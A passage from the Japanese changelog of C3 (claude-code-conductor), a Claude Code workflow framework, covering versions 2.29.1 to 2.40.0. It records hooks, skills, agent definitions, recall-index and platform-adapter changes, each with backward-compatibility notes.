- 環境変数（`C3_TIER_EPSILON` / `C3_TIER_COST_LAMBDA` / `C3_ESCALATION_THRESHOLD`）・`LEARNING_THRESHOLD=30`・cost-aware tie-break のロジックは不変。
- pip 側のみ更新済みで `.claude/` 未更新（`c3 update` 未実行）の環境でも、deprecated シムにより旧 hook（select_tier.py）はクラッシュせず uniform 表示に自然フォールバックする。

## [2.40.0] - 2026-06-30

### 追加

- **`c3 init` が非 git ディレクトリで同意の上 `git init` を実行**: C3 の並列実装（parallel-agents skill）は `isolation: "worktree"` で git worktree を使うため、対象ディレクトリが git リポジトリでないと実装フェーズで worktree 生成時に初めてハードエラーになっていた（失敗が実装まで遅延する UX 欠陥）。`c3 init` の時点で git 不在を検出し、**同意ベースで** `git init` まで済ませることで後の worktree 失敗を未然に防ぐ。C3 の核「`.claude/` に閉じる可逆性」を尊重し、黙って `.git/` を作る驚きは避ける設計。
  - **検出**: `git rev-parse --is-inside-work-tree` で判定。既に git 管理下（親が repo のサブディレクトリを含む）なら何もしない（入れ子 repo を作らない）。
  - **同意モデル**（非 git の場合のみ）: `--no-git` → init せず誘導メッセージのみ / `--git` → 確認なしで `git init`（CI・非対話の明示 opt-in）/ どちらも無し → TTY なら `[Y/n]` 確認・非 TTY なら `input()` を呼ばず警告のみ（黙って `.git/` を作らない・ハング回避）。
  - **失敗時**: git コマンド不在・`git init` 失敗・タイムアウトのいずれも警告に倒し、`.claude/` の scaffold は成功扱い（`c3 init` の exit code に影響させない）。
  - 新規 `src/c3/gitutil.py`（`GitStatus` Enum・`detect_git_status()` / `git_init()`、subprocess を `shell=False`・固定引数リスト・`timeout=10`・`encoding="utf-8"` で実行）に git プリミティブを分離し、UI 層（`cli_init.py`）と責務分離。

### 後方互換

- 既存の `c3 init`（git 管理下・`--target`・`--platform` 等）の挙動は不変。新フラグ `--git`/`--no-git` は opt-in。非 TTY（Claude Code の Bash ツール経由・CI）では従来どおり `.claude/` scaffold のみ行い git には触れない。公開 API・CLI 既存オプション・DB スキーマに変更なし。**破壊的変更なし**。

## [2.39.0] - 2026-06-24

### 改善

- **セッション開始・setup 完了の全 Bash ブロックを `session_guard.py` に集約し、Bash 許可ダイアログを恒久解消**: `/init-session`・`/start`・`/setup` の各スキルで実行していた `mkdir`＋`printf` でのフラグ書き込み・`setup` 実行済み判定・`init-session` 実行済み判定を**複合 Bash（`if`／`$()`／リダイレクトを含む 3 ブロック）**として実行しており、セッション開始時・`/setup` 完了時に Bash 許可ダイアログが出ていた。複合 Bash は `settings.json` の allow プレフィックス一致が効かない（`if`／`$()`／リダイレクトは静的解析不可）ため、許可を事前登録できなかった。全ブロックを単一の Python エントリ `.claude/skills/init-session/scripts/session_guard.py {mark|check|setup-mark}` に集約し、`settings.json` に `Bash(python .claude/skills/init-session/scripts/session_guard.py*)` の 1 行 allow を追加することでダイアログを恒久的に解消した。

### 仕組み

- **`session_guard.py mark`**（`/init-session` が起動直後に実行）: `.claude/state/` を作成し `init_session.flag` に `CLAUDE_CODE_SESSION_ID` を書き込み、`coding-standards.md` または `setup_done.flag` の有無で `SETUP_DONE` / `SETUP_NEEDED` を stdout に出力する。
- **`session_guard.py check`**（`/start` のガードが実行）: `init_session.flag` を読み（CR/LF 除去＋strip）、`CLAUDE_CODE_SESSION_ID` と一致すれば `INIT_DONE`、不一致・未書き込みなら `INIT_NEEDED` を出力する。
- **`session_guard.py setup-mark`**（`/setup` の Phase 4 完了時に実行）: `setup_done.flag` を `.claude/state/` に書き込む。これにより `/setup` 完了フラグの書き込みも Python スクリプト経由に統一され、`/setup` 初回実行時の Bash 許可ダイアログも解消した。
- 挙動は旧 Bash と等価（フラグ書き込み・判定結果・出力文字列が一致）。冒頭で stdout/stderr を UTF-8 へ reconfigure（CLAUDE.md §9 準拠）。

### 後方互換

- スキルの利用方法・フラグの配置（`.claude/state/`・gitignore＋配布除外済み）・判定ロジックに変更なし。サブコマンドが `{mark|check}` → `{mark|check|setup-mark}` の 3 種に増えたが、既存呼び出しは影響なし。公開 API・CLI・DB スキーマに変更なし。**破壊的変更なし**。

## [2.38.0] - 2026-06-16

### 追加

- **オンボーディング動線の自走化（`/start` → `/init-session` → `/setup` の自動チェーン）**: C3 初導入プロジェクトで「最初に `/start` を打ち、規約未設定（`/setup` 未実行）のまま開発が始まる」事故を防ぐ。`/start` 実行時に当該セッションで `/init-session` が未実行なら自動で先行実行し、`/init-session` 実行時にプロジェクト規約が未設定なら `/setup` を自動で連鎖実行する。最初に打つコマンドが `/start` でも `/init-session` でも正しい順序に揃う。「自動」はコマンドを覚えていなくても連鎖起動される意味で、`/setup` 自体のヒアリング応答は引き続き必要（規約設定を無人スキップするわけではない）。

### 仕組み

- **setup 実行済み判定** = `.claude/rules/coding-standards.md` の存在（setup の生成物・利用先で git 追跡され永続）**または** `.claude/state/setup_done.flag` の存在。`/setup` は Phase 4 でこのフラグを書く。
- **init-session 実行済み判定（セッション単位）** = `.claude/state/init_session.flag` の中身が現在の `CLAUDE_CODE_SESSION_ID` と一致するか。`/init-session` は本体開始直後にこのフラグを書く。
- **ループ回避**: `/init-session`（Step 5「ワークフローで始める」）が `/start` を呼び戻しても、`/start` のガードは init_session.flag の一致を見て `/init-session` を再実行しない。`/start` から呼ばれた `/init-session` は `from-start` 引数で Step 4（開始方法選択）・Step 5・Step 1.5 由来の陳腐化タスク確認プロンプトをスキップし、復元サマリのみ提示して `/start` に戻る。
- マーカーは `.claude/state/`（gitignore＋配布除外済み）に置くため 3 ファイル同期は不要。配布元リポジトリには誤発火防止用の `setup_done.flag` を 1 つ配置（コミット・配布されない）。

### 後方互換

- 既存の手動順序（`/init-session` → `/setup` → `/start`）は引き続き有効。公開 API・CLI・DB スキーマに変更なし。**破壊的変更なし**。

## [2.37.0] - 2026-06-16

### 変更

- **recall の索引バックエンドを chroma-hnswlib（C++ 拡張）から numpy ブルートフォース cosine 検索へ置換**: C++ コンパイラ（Microsoft Visual C++ Build Tools）が無い環境で `pip install claude-code-conductor` が失敗する問題を解消。numpy は全環境に wheel が提供されておりコンパイル不要。recall のコーパスは 1 ユーザーの `.claude/` 規模（数千チャンク）で近似最近傍の高速化が不要なため、numpy の総当たり cosine 検索で十分。索引は次回 `c3 recall rebuild` 実行時に自動で numpy 形式へ再生成される。アップグレード直後・初回 rebuild 完了までの間は recall が一時的に結果を返さない（`c3 recall rebuild --force` で即時再生成可能）。`recall.hnsw` ファイル名は後方互換のため維持（中身が numpy ペイロードに変わる）。関連フック（`recall_inject.py` / `recall_autorebuild.py`）は無改修で動作する。`load()` は不正形状・旧 hnswlib バイナリ・破損ファイルを検出すると `False` を返して全再構築フォールバックに繋ぐ（`np.load(allow_pickle=False)` で pickle 経路は遮断）。

### 依存

- `chroma-hnswlib>=0.7.6` を削除し `numpy>=1.22` を追加。`LICENSES/chroma-hnswlib-*` を削除し `LICENSES/numpy-LICENSE`（BSD-3-Clause）を追加。

### 後方互換

- 公開 API・CLI・索引ファイル名（`recall.hnsw`）・meta スキーマに変更なし。索引は自動再生成のため migration 操作は不要。**破壊的変更なし**。

## [2.36.0] - 2026-06-14

**セッションファイルに「現在地」フィールドを新設し、コンテキスト圧縮（コンパクト）後の肥大ループとワークフロー無視を同時に解消（hook・skill 手順の変更／破壊的変更なし）**: 200K コンテキスト運用で、セッション復元（コンパクト後・`/init-session`）の経路が「構造のない丸投げ」になっていたことが 2 つの症状を生んでいた。(1) **コンパクト肥大ループ**: `pre_compact.py` がコンパクト直前に状態を無上限追記させ、`restore_session.py` がコンパクト後に `## 残タスク` / `## うまくいったアプローチ` / `## 試みたが失敗したアプローチ` の 3 セクションを完了済み `- [x]` 行も含め丸ごと再注入し続けるため、コンテキスト使用率が上がり→さらにコンパクトが早まる正のフィードバックになっていた。(2) **ワークフロー無視**: 復元時にフェーズ状態が単なる ToDo として注入されるだけで「dev-workflow 進行中・skill 経由で再開せよ・Approval Flow を守れ」の指示が無く、`/init-session` の「続きから作業する」も「そのまま作業に入る」となっていたため、復元後に dev-workflow を飛ばして直接着手しがちだった。両症状の根は同じ「復元時に構造化された現在地が無い」ことであり、`現在地:` の 1 行フィールドを新設して構造化することで、再注入を小さく保ちつつワークフロー復帰を確実化する。

### 追加

- **`.claude/hooks/session_utils.py`**: `create_session_template()` のテンプレートに `現在地:` 行（`DURATION:` 直後）を追加。デフォルト空＝「ワークフロー外（自由作業）」。あわせて単一行値のサニタイズ共通関数 `sanitize_value()` を新設（C0 制御文字・DEL・C1・U+2028/U+2029 除去 + `-->`→`-- >`、タブは保持）。`append_checkpoint` の label サニタイズも本関数に統一（body は複数行 Markdown 保持のため非適用）。

### 変更

- **`.claude/hooks/restore_session.py`**: コンパクト後の再注入を構造化。(a) `現在地:` を最優先で読み、非空かつ `完了` でなければ「⚠️ dev-workflow 進行中（現在地: …）。残作業に直接着手せず、対応 skill（develop / review-phase / start）経由で再開し、各エージェント出力後の Approval Flow を守ること。」を出力冒頭に注入。(b) `## 残タスク` は `- [ ]` 未完了行のみ注入（`- [x]` 完了行を除外）。(c) `## うまくいったアプローチ` / `## 試みたが失敗したアプローチ` は末尾 15 行（`APPROACH_TAIL_LINES`）に上限化。(d) 3 セクションを行単位でサニタイズ。(e) セッションファイル名 `date_str` を `^\d{8}$` で検証。
- **`.claude/hooks/pre_compact.py`**: `SAVE_INSTRUCTION` を「無上限に書き出す」から「`現在地:` を現在のフェーズに更新し、`## 残タスク` をチェックリストとして更新（完了は `- [x]` 化・不要行は整理）」へ変更し、肥大を発生源で抑制。
- **`.claude/skills/dev-workflow/SKILL.md`**: 各フェーズ承認時に `- [x]` 化と同時に `現在地:` を次フェーズへ更新する手順を総則＋各箇所に併記（フェーズ E 完了時は `現在地: 完了`）。
- **`.claude/skills/parallel-agents/SKILL.md`**: Wave 完了処理に `現在地:` 更新を併記。
- **`.claude/skills/init-session/SKILL.md`**: Step 5「続きから作業する」を、`現在地:` が進行中なら対応 skill 経由で該当フェーズから再開し Approval Flow を守る案内に変更（空または `完了` なら従来どおり直接着手）。

### 後方互換

- `現在地:` 行が無い既存フォーマットの `.tmp` ファイルでも `restore_session.py` / `stop.py` はクラッシュせず従来どおり動作する（regex 不一致時は空扱い）。公開 API・CLI・DB スキーマに変更なし。**破壊的変更なし**・migration 不要。

### 注意

- 本変更は hook（`session_utils` / `restore_session` / `pre_compact`）と skill 手順の変更。`c3 update` 適用後、次回のコンパクト・セッション復元から新挙動が反映される（新規 agent 定義の追加ではないためセッション再起動は不要）。

## [2.35.0] - 2026-06-10

**並列実行 worktree の cwd リーク（Claude Code [Issue #28017](https://github.com/anthropics/claude-code/issues/28017)）への暫定ワークアラウンドを追加（手順追加・破壊的変更なし）**: `isolation: "worktree"` の Agent 完了後に親セッションの作業ディレクトリ（cwd）が worktree（`.claude/worktrees/agent-*`）内へ移動したまま戻らない Claude Code の既知バグ（「Task tool with isolation=worktree leaks CWD to parent session」・closed as duplicate・複数 OS で報告）により、wave 完了処理（成果物の取り込み・コミット・worktree 削除）が誤ったディレクトリで走り、特に worktree ディレクトリの削除に失敗する事象がある。公式修正までの暫定対応として、`parallel-agents` skill の wave 完了処理の先頭で **無条件に cwd をプロジェクトルートへ戻す手順 `2-F-0`** を追加した。

### 追加

- **`.claude/skills/parallel-agents/SKILL.md` 2-F-0（親 cwd をプロジェクトルートへ復帰・無条件・必須）**: 各 wave の完了処理（2-F）の最初で `cd <ROOT>`（`<ROOT>` = 最初の worktree Agent 起動前の cwd の絶対パス）を無条件で実行する。cwd が漏れていなくても無害。Issue が挙げる公式ワークアラウンド "manually cd back" に準拠。これにより後続の 2-F-1（取り込み）・2-F-2（コミット）・2-F-3（削除）が常にプロジェクトルートで実行され、worktree 削除失敗を回避する。

### 後方互換

- 手順を 1 ステップ追加しただけで、wave の成果物・コミット内容・削除結果は変わらない。公開 API・CLI・DB スキーマ・hook・コード挙動に変更なし。**破壊的変更なし**・migration 不要。
- 既存の 2-F-3（worktree クリーンアップ）はフォールバック型の手順を温存。本対応は公式修正までの暫定ワークアラウンドであり、ワークアラウンドが効かない場合も従来どおり残留チェック＋手動削除で吸収できる。

### 注意

- 本変更は `parallel-agents` skill（`/develop` のフェーズ D で間接起動）の手順追記。`c3 update` 適用後、次回の並列実装 wave から新手順が読まれる（新規 agent 定義の追加ではないためセッション再起動は不要）。

## [2.34.0] - 2026-06-09

**設計・計画監査ゲート `design-critic` を追加（機能追加・opt-in・破壊的変更なし）**: 標準ワークフローのフェーズ C（計画）とフェーズ D（実装）の間に、実装前の設計・計画を第三者として敵対的に監査する opt-in ゲート **C-3** を新設した。ブログ記事「Automated Doubt Development Process」に着想を得た「自動化された疑念」を C3 に取り込み、**実装中に発覚していた手戻り（前提崩れ・曖昧さ・抜け漏れ）を実装前に検出**することを狙う。新規 read-only サブエージェント `design-critic` が requirements/architecture/plan を 3 レンズ（前提発掘 `[DC-AS]` / 曖昧さ `[DC-AM]` / 抜け漏れ `[DC-GP]`）で監査し、各 finding に**起因層（A要件 < B設計 < C計画）**を付与する。findings は起因層に応じて正しい上流フェーズへ戻す**層別ルーティング**で対応する（設計起因を計画フェーズに戻しても直らない問題を回避）。

### 追加

- **`.claude/agents/design-critic.md`（新規・配布 agent）**: 設計・計画監査担当の read-only 第三者サブエージェント（code-reviewer と同型・ソース編集不可・`design-review-report` のみ Write）。`memory: project` / `permissionMode: bypassPermissions` 付き。
- **`.claude/skills/dev-workflow/references/design-critic-rubric.md`（新規・配布 rubric）**: 3 レンズの着眼点・finding 必須項目（重要度／起因層／該当箇所／問題点／実装前に確認すべきこと）・`design-review-report` 出力形式を定義。
- **`.claude/skills/dev-workflow/SKILL.md` フェーズ C-3（計画監査ゲート）**: opt-in（監査する/スキップ）→ design-critic 起動 → findings 承認フロー（フェーズ E と同型）→ 層別ルーティング（`[対応予定]` finding の最上流起因へピンポイント戻し）→ 修正後の再監査（選択式・無限ループ防止）。スキップ時はノーオペでフェーズ D へ。
- **`.claude/skills/start/SKILL.md` Step 0**: アーカイブ対象（レビュー分類）に `design-review-report-*.md` を追加。

### 後方互換

- フェーズ C-3 は独立 opt-in ゲートとして追記。スキップ時は従来の C→D 遷移と同一でノーオペのため、**既存ワークフローに影響なし**。公開 API・CLI・DB スキーマ・hook・コード挙動に変更なし。**破壊的変更なし**・migration 不要。

### 注意（有効化にセッション再起動が必要）

- `design-critic` は新規サブエージェント定義のため、`c3 update` でファイルが追加された**直後のセッションでは agent レジストリに登録されず起動できない**（Claude Code はセッション開始時に agent 定義をロードする）。**次回セッションから利用可能**になる。フェーズ C-3 を通る際、当該セッションで agent が見つからない場合はセッションを再起動すること。
- プラットフォームアダプター（Codex/Cursor/OpenCode）への design-critic 反映は本リリースのスコープ外（Claude Code のみ）。`c3 init --platform opencode` 等では `.claude/agents/design-critic.md` が自動で subagent として生成されるが、ワークフロー組み込み（C-3）は Claude Code 専用。

## [2.33.0] - 2026-06-08

**配布 `CLAUDE.md` の「C3 Managed」セクション撤去とドキュメント同期（挙動不変・破壊的変更・migration なし）**: `.claude/CLAUDE.md` 末尾の `## C3 Managed` セクション（`@rules/promoted/index.md` の `@import` ＋「手動編集しないこと」コメント）を撤去した。Claude Code 公式仕様で `.claude/rules/` はサブディレクトリ含め**再帰的に自動ロード**される（`paths:` 無しは `CLAUDE.md` と同等優先度で全文ロード）ため、`rules/promoted/` は `@import` が無くても context に載る。include は冗長で、かつ「ファイル全体が `c3 update` で上書きされる配布物」なのに 1 セクションだけ「手動編集禁止」と書くのは誤解を招くため撤去した。v2.1.168 実機 `/context` で「`@import` 無しでも昇格ルール（個別ファイル＋`index.md`）が自動ロードされる」ことを検証済み。

### 変更

- `.claude/CLAUDE.md`: 末尾「## C3 Managed」セクション（区切り `---` ＋ `@rules/promoted/index.md` include ＋手動編集禁止コメント）を撤去。promoted rules は `rules/` 再帰自動ロードで従来どおり常時注入される。
- `.claude/docs/config-policy.md` / `.claude/docs/taxonomy.md`: promoted rules の記述を「`@import` で include」→「`rules/` 再帰自動ロード（`@import` 不要）」へ是正。config-policy.md の promote-pattern 追記機構の記述を実装（昇格ルールは `YYYYMMDD-{id}.md` 個別ファイル＋`index.md` 目録行）に合わせて正確化。バージョン表記を v2.33.0 に更新。

### 後方互換

- ドキュメント/設定の記述変更のみ。公開 API・CLI・DB スキーマ・hook・コード挙動に変更なし。promoted rules のロード経路は `@import` → `rules/` 再帰自動ロードに変わるが、両者とも同じ内容を context に注入するため実体は不変（実機検証済み）。**破壊的変更なし**・migration 不要。

## [2.32.0] - 2026-06-07

**recall 索引の自動リビルドを配布物に追加（機能追加・破壊的変更なし）**: 配布元で試作・運用していた Stop hook `recall_autorebuild.py` を配布物（`.claude/hooks/`）へ昇格し、全利用先で**既定有効**にした。セッション終了（Stop）ごとに recall 索引（`.claude/state/recall.hnsw`）が stale かを stat のみで軽量判定し、stale なら `c3 recall rebuild` を detached background プロセスで起動して索引を自動で新鮮化する。LLM 非関与の決定論的 CLI を呼ぶだけなので、過去に `llm_summary.md`（summarize-memory）廃止の真因となった LLM 出力汚染・Stop 自己再トリガーループは原理的に発生しない。

### 追加

- **`.claude/hooks/recall_autorebuild.py`（新規・配布 hook）**: Stop hook。Mode1=判定して detached spawn、Mode2（`--rebuild-worker`）=`python -m c3.cli recall rebuild --target <root>` を実行しロックを finally で解放。多重ガード: 索引未構築なら no-op（`index_exists`）／stale でなければ skip／git worktree では skip（parallel-agents 中の多重リビルド回避）／ロック（`O_CREAT|O_EXCL` + TTL 600s・stale 回収）で多重起動防止／常に exit 0（Claude のターンをブロックしない・`decision:block` を出さない）／spawn 子 env から `ANTHROPIC_`/`CLAUDE_`/`OPENAI_` を除外／Windows は `CREATE_NO_WINDOW`／3 OS 対応。`C3_RECALL_AUTOREBUILD_DISABLE=1` で無効化、`C3_RECALL_AUTOREBUILD_DEBUG=1` で worker stderr 継承。
- **`.claude/settings.json` の Stop に登録**（`session_stop.py` と並列）し、`Bash(python .claude/hooks/recall_autorebuild.py*)` を allow に追加。

### 後方互換

- 追加 hook のみで公開 API・CLI・DB スキーマ・他 hook に変更なし。recall 索引を構築していない利用先では `index_exists` で no-op となり無影響。既定有効だが `C3_RECALL_AUTOREBUILD_DISABLE=1` でオプトアウト可能。**破壊的変更なし**・migration 不要。

## [2.31.1] - 2026-06-06

**ドキュメント PATCH（コード変更・破壊的変更・migration なし）**: v2.31.0 で導入した動的ヒアリング/設計ルーブリックの Step 1（既知情報の取り込み）に、**資料ドリブンの壁打ち**を明文化した。ユーザーが提示した資料（PDF / 画像 / 既存の要件定義書・ドキュメント等）を Read で読み込み、床観点の判明マークに反映する。ユーザーに指示書の事前執筆を求めず、既に持っている資料を土台に未知だけを動的に掘る方針。

### ドキュメント

- `.claude/skills/dev-workflow/references/interview-rubric.md` / `design-rubric.md` の Step 1 に「ユーザー提示資料があれば Read で読み込み観点を判明マーク（事前執筆は求めない）」を 1 行ずつ追記。

### 後方互換

- reference ファイル本文への追記のみ。`SKILL.md`・公開 API・CLI・DB スキーマ・hook に変更なし。資料は元々会話コンテキストとして読めるため挙動の実体変化はなく、rubric の指示を明示化しただけ。**破壊的変更なし**・migration 不要。

## [2.31.0] - 2026-06-06

**標準ワークフローのヒアリング/設計フェーズを動的化（機能改善・破壊的変更なし）**: `dev-workflow` のフェーズ A（interviewer）と フェーズ B（architect）の固定 `AskUserQuestion` テンプレ（毎回同じ4択・3択）を、ルーブリック型ハイブリッドの動的生成に置き換えた。「聞く観点カテゴリ＝固定（予測可能）／質問文・選択肢・深掘り＝動的（タスク固有）」を両立させ、固定テンプレでは拾えなかった観点（特に成功条件／受け入れ基準）を掘れるようにする。

### 追加

- **`.claude/skills/dev-workflow/references/interview-rubric.md`（新規）**: フェーズ A の動的ヒアリング指針。床5観点（背景・目的／スコープ境界／制約・前提／非機能要件／成功条件）を固定の「カバレッジ床」として持ち、質問文・選択肢はタスク固有に動的生成する。会話・既存 requirements-report で判明済みの観点は再質問しない。ガードレール（上限6問・床充足で即停止・深掘りは設計を左右する不明点のみ1問）と report 生成前の self-check（空欄は推測で埋めず「未確定事項」として明示）を規定。対話余白型（自由記述寄り・`Other` 常設）。
- **`.claude/skills/dev-workflow/references/design-rubric.md`（新規）**: フェーズ B の動的設計確認指針。床4観点（技術スタック制約／要件から導く設計判断ポイント／非機能の実現方針／トレードオフ分岐）。技術スタック制約を起点に設計判断ポイントを動的に列挙する構造化型。上限4問・床充足で即停止・self-check 付き。

### 変更

- **`dev-workflow/SKILL.md` フェーズ A**: 固定テンプレ A-1/A-2/A-3（背景・制約・非機能の3つの固定 `AskUserQuestion`）を `interview-rubric.md` 参照の動的ヒアリング手順に置換。
- **`dev-workflow/SKILL.md` フェーズ B**: 固定3択の B-1（技術スタック確認）を `design-rubric.md` 参照の動的確認に置換し、既に動的だった B-2 と統合。
- A-4 / B-3（requirements-report・architecture-report の生成と承認）、承認フロー、セッションファイルの `[x]` 化タイミング、知識蓄積セクションは**無改変**。

### 後方互換

- 変更は `.claude/skills/dev-workflow/` 配下（SKILL.md と新規 references 2件）のみ。公開 API・CLI・DB スキーマ・他フェーズ（C/D/E）・hook に変更なし。`AskUserQuestion` を使う対話フロー自体は維持され、利用者から見た承認フローは不変。**破壊的変更なし**・migration 不要。

## [2.30.0] - 2026-06-02

**新プラットフォーム adapter（機能追加・破壊的変更なし）**: `c3 init --platform opencode` で [OpenCode](https://opencode.ai) 向けの adapter を生成できるようになった。`.claude/` を canonical source としたまま、`AGENTS.md`（C3 専用 managed block）と `.opencode/agents/c3-*.md` / `.opencode/agents/c3-skill-*.md` を派生生成する。外部コントリビューター（PR #3 / @ma2tak）の実装に、C3 側でテスト・ドキュメント整備を追加してリリースする。

### 追加

- **OpenCode adapter（`c3 init --platform opencode`）**: `SUPPORTED_PLATFORMS` に `opencode` を追加。生成物は (1) `AGENTS.md` に C3 workflow の存在と `@c3-*` agent の使い方を記す managed block（Codex とは別マーカー `<!-- BEGIN/END C3 OPENCODE ADAPTER -->`）、(2) `.claude/agents/<name>.md` から変換した `.opencode/agents/c3-<name>.md`（`interviewer`/`architect`/`planner` は `mode: all-purpose`、他は `mode: subagent`）、(3) `.claude/skills/<name>/SKILL.md` から変換した `.opencode/agents/c3-skill-<name>.md`（`mode: all-purpose`）。`c3 init --platform all` にも含まれる。
- **OpenCode adapter のテスト（`tests/test_adapters.py`）**: 外部 contract から書く既存方針に倣い、`_opencode_agent_md` の必須キーと mode マッピング（interactive 3 種 / その他）、`_skill_to_opencode_agent_md`、`_opencode_agents_section` の rules / CLAUDE.md 注入と空時の省略、`scaffold_adapters((opencode,))` の生成ファイル・managed block・冪等性・`.claude/` 不在時 `FileNotFoundError` を固定する回帰テストを追加。

### 動作仕様（既知の差分）

- **MCP を生成しない**: OpenCode adapter は `.codex/config.toml` / `.cursor/mcp.json` のような MCP 設定を作らない。`AskUserQuestion` は `AGENTS.md` の指示に従ってユーザーへ直接確認する方式（`multiSelect: true` は複数選択の質問として維持）。
- **`tools` 一律付与**: 生成される agent / skill には一律で `bash/read/edit/write/websearch` を付与する。Claude 側 frontmatter の細かな `tools` 制限は反映されない（C3 の `code-reviewer` / `security-reviewer` は Claude 側でもレポート出力のため `write` を持つ）。

### ドキュメント

- `.claude/docs/platform-adapters.md`（§1 選択肢・§2 生成物・§6 動作差分・§7 既知の制限）、`.claude/CLAUDE.md`（Platform Compatibility）、`README.md`、`docs/cli-reference.md`、`docs/getting-started.md`、`ARCHITECTURE.md` に `opencode` を追記。

### 後方互換

- 既存プラットフォーム（claude / codex / cursor）の生成物・挙動に変更なし。`opencode` は明示指定（または `all`）時のみ生成される追加機能。**破壊的変更なし**・migration 不要。

## [2.29.4] - 2026-05-31

**ドキュメント PATCH（コード変更・破壊的変更・migration なし）**: Anthropic 公式「Prompting best practices」（Claude Opus 4.8 / Sonnet 4.6 等の最新モデル向け）の推奨を C3 の agent 定義に反映。`code-reviewer` / `security-reviewer` / `developer` / `wt_developer` の 4 定義にプロンプト文言を 1 行ずつ追加した。コード・公開 API・DB スキーマに変更なし。

### ドキュメント

- **`code-reviewer` / `security-reviewer`: 発見段階の役割が「網羅（coverage）」であることを明記**: 公式 BP の「code review harness の recall 低下対策」を反映。最新モデルは "conservative" / "high-severity のみ" 等の抑制指示を忠実に守り、調査はしても指摘を report しない傾向がある。これを防ぐため「発見段階の役割は網羅であり取捨選択ではない。Low / 低確信度の指摘も握り潰さず report する（`MEMORY.md` の許容例外・脅威モデル外として合意済みの観点は除く）。重大度・確信度による最終的な絞り込みは下流（planner → ユーザー承認）に委ねる」を `During` セクションに追記。
- **`developer` / `wt_developer`: test-overfit / hard-coding 回避を明記**: 公式 BP の「テストを通すことへの過集中回避」を反映。Green フェーズの「最小限のコードのみ書く」の直後に「最小限であっても汎用解を書く。テスト入力に hard-code して通すこと・特定テストケースだけに効く workaround は禁止。全ての valid input に対し正しい一般ロジックを実装する（『最小限』と『汎用解』は両立する）」を追記。既存の「将来の拡張禁止」とは矛盾しない（スコープを足さず・しかし test 入力に過適合しない）。

### 後方互換

- agent 定義本文（散文・プロンプト文言）の追記のみ。frontmatter・公開 API・CLI・DB スキーマに変更なし。migration 不要。**破壊的変更なし**。
- agent 定義の内容を assert するテストは存在しない。`.claude/agents` に触れる構造系テスト（adapter 生成 / 削除検出 / invocation hook / `cli list`）は全て green を確認済み。

## [2.29.3] - 2026-05-28

**ドキュメント + 配布調整 PATCH（コード変更・破壊的変更・migration なし）**: sdist への `ARCHITECTURE.md` 同梱と、`deletions.txt` 機構導入（v2.18.0）以前の削除 23 件の遡及追記をまとめてリリース。利用先で次回 `c3 update` 時に古い `.claude/` 残骸が除去される範囲が広がる。コード・公開 API・DB スキーマに変更なし。

### ドキュメント

- **`ARCHITECTURE.md` を sdist に同梱**: `pyproject.toml` の `[tool.hatch.build.targets.sdist].include` に追記。`pip download` や `pip install --no-binary :all:` で sdist を受け取った利用者もリポジトリルート直下の C3 アーキテクチャ地図を読めるようになる。wheel への同梱は引き続きなし（wheel 利用者は GitHub で参照）。
- **`.claude/deletions.txt`: v2.18.0 前の削除 23 件を遡及追記**: `deletions.txt` 機構導入（v2.18.0）以前に削除された配布対象ファイルを git 全履歴 × PyPI 公開タグ（v0.2.0〜v2.17.0 の 68 タグ）で全数監査し、漏れ 23 件を追記。v0.2.0〜v1.14.0 を使い続けた利用先で次回 `c3 update` 時に旧 `commands/*.md` 9 件 / 旧 `skills/*.md` 4 件 / `skills/parallel-execution.md` / 初期 hooks 4 件（`session_start.py` 統合前）/ PO (Parallel Orchestra) 関連 5 件が除去される。v2.29.1 で追記した rules→references 3 件と同方針。不在の配布先では no-op（13 段セーフガード）。配布対象外（`reports/*` 等）と未公開ファイル 11 件（どの公開 wheel にも含まれず利用先に届いていない git 履歴上の中間状態）は対象外。

### 後方互換

- コード・CLI・DB スキーマに変更なし。migration 不要。**破壊的変更なし**。
- `deletions.txt` の追記は不在の配布先で no-op。配布対象外と判定された旧ファイルは元から削除されない（13 段セーフガード）。

## [2.29.2] - 2026-05-28

**内部品質リファクタ（振る舞い不変・公開 API 不変・破壊的変更なし）**: v2.29.1 以降に進めたコード負債返済をまとめてリリース。新機能・バグ修正・破壊的変更はなく、`c3.db` などの公開 import は従来どおり動作する。観測可能な変化は「想定内のテーブル未作成（`sqlite3.OperationalError`）のログレベルが warning → debug に下がる」のみ。各リファクタは全テスト緑（1339 passed）・0 regression・全 Python（3.10/3.11/3.12）CI green を確認済み。

### 変更

- **`db.py`: 環境変数解決 3 関数を `_resolve_float_env` に集約（DRY）**: `resolve_cost_lambda` / `resolve_epsilon` / `resolve_escalation_threshold` のほぼ同一だった実装（env 名・デフォルト・有効域だけが違う）を共通ヘルパーに統合。型ナローイングは `typing.cast` で表現。
- **`db.py`: tier-routing パラメータを `_db_params.py` へ分離**: SSOT 定数（`LEARNING_THRESHOLD` / `EPSILON_TIEBREAK` / `COST_LAMBDA_*` / `ESCALATION_THRESHOLD_DEFAULT`）と `resolve_*` を新規モジュールへ。`db.py` は後方互換のため re-export を維持し、`from c3.db import ...` / `from c3 import db; db.X` の両形式が従来どおり動作する（`dir(c3.db)` の公開シンボル集合は分割前と一致）。
- **`usage_ingester.py`: パス traversal 検証の重複を `_safe_resolved_file` に集約（DRY）**: `_ingest_jsonl` / `_read_agent_meta` で重複していた symlink + resolve + project_dir 配下検証を 1 ヘルパーに統合。`cli_update` / `mcp_server` のパス検証は意味（段階別エラー返却・strict 存在必須）が異なるため共通化対象外とした。
- **`db.py`: 例外分類を 10 関数で統一**: 想定内の `sqlite3.OperationalError`（テーブル未作成）は debug、想定外の `Exception` は warning に分類（既存 4 関数のパターンに合わせる）。graceful degradation の catch-all は意図的に維持（狭めない）。情報漏洩防止のため型名のみログ（生メッセージは出さない・既存方針を踏襲）。

### ドキュメント

- **`/ARCHITECTURE.md` を新設（リポジトリルート・配布対象外）**: `c3` パッケージと `.claude/` フレームワークの二層構造・ランタイムのオーケストレーション・hook ライフサイクル（settings.json と照合済み）・知能基盤（c3.db / recall）・ビルド/配布パイプラインを 1 枚に集約。既存の taxonomy.md / config-policy.md への索引役に徹する。

### 後方互換

- 公開 API（`c3.db` の import）・CLI・DB スキーマに変更なし。migration 不要。**破壊的変更なし**。
- 唯一の観測可能な差分: 想定内 missing-table のログレベルが warning → debug（ログノイズ削減）。

## [2.29.1] - 2026-05-27

**`deletions.txt` 遡及追記（rules→references 移動 3 ファイル）**: v2.15.0 で `.claude/rules/` から `.claude/skills/dev-workflow/references/` へ移動した 3 つのチェックリストが `deletions.txt` に未記載だった漏れを修正。配布先が次回 `c3 update` で旧 `.claude/rules/` の常時ロード残骸を除去できるようになる。**コード変更なし・破壊的変更なし・migration なし**。

### 修正

